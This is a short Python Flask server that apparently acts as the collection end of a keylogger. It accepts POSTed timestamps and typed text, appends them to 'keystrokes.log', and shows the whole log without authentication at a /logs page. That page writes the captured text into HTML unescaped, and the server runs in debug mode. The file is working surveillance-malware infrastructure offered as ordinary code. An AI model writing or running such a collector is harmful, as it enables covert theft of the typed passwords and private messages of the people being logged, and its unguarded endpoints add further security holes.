from flask import Flask, request, jsonify
import datetime

app = Flask(__name__)

LOG_FILE = "keystrokes.log"

@app.route("/log", methods=["GET", "POST"])
def log_key():
    if request.method == "POST":
        data = request.json   # always assign first

        if not data or "time" not in data or "text" not in data:
            return jsonify({"status": "error", "message": "Invalid payload"}), 400

        time = data["time"]
        text = data["text"]

        with open(LOG_FILE, "a") as f:
            f.write(time + '\n' + '  ' + text + '\n')

        return jsonify({"status": "ok", "logged": text})
    # else:
    #     return get_logs()

@app.route("/logs", methods=["GET"])
def get_logs():
    with open(LOG_FILE, "r") as f:
        return "<pre>" + f.read() + "</pre>"


if __name__ == "__main__":
    app.run(port=5000, debug=True)
